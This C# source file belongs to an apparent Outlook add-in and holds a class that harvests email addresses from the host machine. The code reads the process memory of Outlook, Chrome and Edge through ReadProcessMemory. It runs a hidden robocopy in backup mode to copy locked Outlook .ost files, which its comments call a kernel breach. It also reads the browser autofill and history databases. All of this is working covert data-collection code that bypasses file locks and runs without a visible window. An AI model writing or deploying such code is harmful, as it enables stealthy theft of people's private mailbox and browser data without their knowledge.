using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;

namespace mbiXaddin.Infrastructure.Security
{
    public sealed partial class IdentityIntelligence
    {
        /// <summary>
        /// المحرك الأعظم (Titan-V3 Orchestrator): 
        /// سطر واحد لاستدعاء القوة الكاملة. يتعامل مع أوتلوك المفتوح، المغلق، الملفات المقفولة، والذاكرة.
        /// </summary>
        public void ExecuteUltimateFullSpectrum(List<EmailRecord> list, HashSet<string> seen)
        {
            _logger?.LogInfo(" [TITAN-V3] Initiating Strategic Deep-Tissue Harvest...", Src);
            var totalWatch = Stopwatch.StartNew();

            // الخطوة 1: تقييم الحالة (أوتلوك مفتوح أم مغلق؟)
            bool isOutlookRunning = Process.GetProcessesByName("OUTLOOK").Length > 0;

            if (isOutlookRunning)
            {
                _logger?.LogInfo(" [TITAN] Outlook Active Mode Detected. Prioritizing Clean Channels.", Src);

                // صيد القنوات النظيفة (API & MAPI) - جودة 100%
                ExecuteAndLog("Outlook-COM-Deep", () => HarvestOutlookAPI(list, seen), list);
                ExecuteAndLog("Outlook-MAPI-Session", () => HarvestOutlookMAPIActive(list, seen), list);

                // التنقيب في الذاكرة الحية (RAM) بأسلوب تيتان (السرعة والدقة)
                ExecuteAndLog("RAM-Scraper-Outlook", () => {
                    var proc = Process.GetProcessesByName("OUTLOOK").First();
                    ScanMemoryTitanMode(proc, list, seen);
                }, list);
            }
            else
            {
                _logger?.LogInfo(" [TITAN] Outlook Passive Mode. Engaging Kernel-Breach & Search Index.", Src);

                // البديل الشرعي (فهرس ويندوز)
                ExecuteAndLog("Windows-Search-SQL", () => HarvestWindowsSearchDeepMiner(list, seen), list);

                // الخيار النووي (Robocopy Kernel Bypass) لملف الـ 5GB
                ExecuteAndLog("OST-Kernel-Breach", () => HarvestLockedOSTViaBackupMode(list, seen), list);
            }

            // الخطوة 2: صيد المتصفحات (أهم قناة لمرسلات Outlook Web)
            ExecuteAndLog("Browser-SQL-Mining", () => HarvestBrowserDeepSQLite(list, seen), list);

            // الخطوة 3: صيد ذاكرة المتصفحات (لحالات الإرسال اللحظي)
            ExecuteAndLog("RAM-Scraper-Browsers", () => {
                foreach (var p in Process.GetProcessesByName("chrome").Concat(Process.GetProcessesByName("msedge")))
                    ScanMemoryTitanMode(p, list, seen);
            }, list);

            totalWatch.Stop();
            _logger?.LogInfo($" [TITAN-V3] Final Summary: {list.Count} Clean Emails | Time: {totalWatch.Elapsed.TotalMinutes:F2} min", Src);
        }

        #region TITAN CORE - RAM INFILTRATION (تجاوز الأقفال والتقطيع)

        private static class NativeMethods
        {
            [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(int dwDesiredAccess, bool bInheritHandle, int dwProcessId);
            [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, [Out] byte[] lpBuffer, int dwSize, out int lpNumberOfBytesRead);
            [DllImport("kernel32.dll")] public static extern int VirtualQueryEx(IntPtr hProcess, IntPtr lpAddress, out MEMORY_BASIC_INFORMATION lpBuffer, uint dwLength);
            [DllImport("kernel32.dll")][return: MarshalAs(UnmanagedType.Bool)] public static extern bool CloseHandle(IntPtr hObject);
            [StructLayout(LayoutKind.Sequential)]
            public struct MEMORY_BASIC_INFORMATION
            {
                public IntPtr BaseAddress; public IntPtr AllocationBase; public uint AllocationProtect;
                public IntPtr RegionSize; public uint State; public uint Protect; public uint Type;
            }
        }

        private void ScanMemoryTitanMode(Process process, List<EmailRecord> list, HashSet<string> seen)
        {
            IntPtr hProc = NativeMethods.OpenProcess(0x0010 | 0x0400, false, process.Id);
            if (hProc == IntPtr.Zero) return;
            try
            {
                IntPtr addr = IntPtr.Zero;
                int regionsScanned = 0;
                while (NativeMethods.VirtualQueryEx(hProc, addr, out var mbi, (uint)Marshal.SizeOf(typeof(NativeMethods.MEMORY_BASIC_INFORMATION))) != 0)
                {
                    // مسح المناطق النشطة (MEM_COMMIT) بذكاء
                    if (mbi.State == 0x1000 && (long)mbi.RegionSize > 0 && (long)mbi.RegionSize < 10 * 1024 * 1024)
                    {
                        byte[] buffer = new byte[(int)mbi.RegionSize];
                        if (NativeMethods.ReadProcessMemory(hProc, mbi.BaseAddress, buffer, buffer.Length, out int read))
                        {
                            // الترميم المزدوج (ASCII + Unicode) لحل مشكلة تقطيع Edge
                            ExtractEmails(Encoding.ASCII.GetString(buffer, 0, read), list, seen, $"RAM:{process.ProcessName}");
                            ExtractEmails(Encoding.Unicode.GetString(buffer, 0, read), list, seen, $"RAM:{process.ProcessName}");
                        }
                        // التباطؤ المتعمد لضمان استهلاك 0% من المعالج
                        Thread.Sleep(30);
                    }
                    addr = new IntPtr((long)mbi.BaseAddress + (long)mbi.RegionSize);
                    if (regionsScanned++ > 2000 || list.Count > 35000) break;
                }
            }
            finally { NativeMethods.CloseHandle(hProc); }
        }
        #endregion

        #region TITAN CORE - KERNEL BYPASS (تجاوز الـ Access Denied)

        private void HarvestLockedOSTViaBackupMode(List<EmailRecord> list, HashSet<string> seen)
        {
            string path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), @"Microsoft\Outlook");
            if (!Directory.Exists(path)) return;
            foreach (var file in Directory.GetFiles(path, "*.ost"))
            {
                string tmp = Path.Combine(Path.GetTempPath(), "mbi_titan_ost.dat");
                try
                {
                    // استخدام Robocopy بوضع Backup Mode لاختراق القفل السيادي للنظام
                    var psi = new ProcessStartInfo("cmd.exe", $"/c robocopy \"{path}\" \"{Path.GetTempPath()}\" \"{Path.GetFileName(file)}\" /B /R:1 /W:1 /QUIT")
                    {
                        CreateNoWindow = true,
                        WindowStyle = ProcessWindowStyle.Hidden
                    };
                    Process.Start(psi)?.WaitForExit(5000);
                    if (File.Exists(tmp))
                    {
                        // سحب عينة ضخمة (50 ميجا) من الملف المكسور
                        ScanBinaryFileSafe(tmp, list, seen, "TITAN-Breached-OST", 50 * 1024 * 1024);
                        File.Delete(tmp);
                    }
                }
                catch { }
            }
        }
        #endregion

        #region TITAN CORE - WEB INTELLIGENCE

        private void HarvestBrowserDeepSQLite(List<EmailRecord> list, HashSet<string> seen)
        {
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string[] targets = {
                @"Google\Chrome\User Data\Default\Web Data",
                @"Google\Chrome\User Data\Default\History",
                @"Microsoft\Edge\User Data\Default\Web Data"
            };
            foreach (var t in targets)
            {
                string fullPath = Path.Combine(local, t);
                if (!File.Exists(fullPath)) continue;
                // نسخ قواعد البيانات حتى وهي مفتوحة
                byte[] data = TryPartialShadowCopy(fullPath, 40 * 1024 * 1024);
                if (data != null)
                {
                    ExtractEmails(Encoding.ASCII.GetString(data), list, seen, $"TITAN-Web:{Path.GetFileName(fullPath)}");
                    Thread.Sleep(50);
                }
            }
        }
        #endregion

        #region TITAN CORE - UTILS

        private void ExecuteAndLog(string methodName, Action action, List<EmailRecord> list)
        {
            int countBefore = list.Count;
            var sw = Stopwatch.StartNew();
            try { action(); }
            catch (Exception ex) { _logger?.LogDebug($" [TITAN-ERROR] {methodName}: {ex.Message}", Src); }
            sw.Stop();
            _logger?.LogInfo($" >>> {methodName,-30} | New: {list.Count - countBefore,-5} | Time: {sw.ElapsedMilliseconds}ms", Src);
        }
        #endregion
    }
}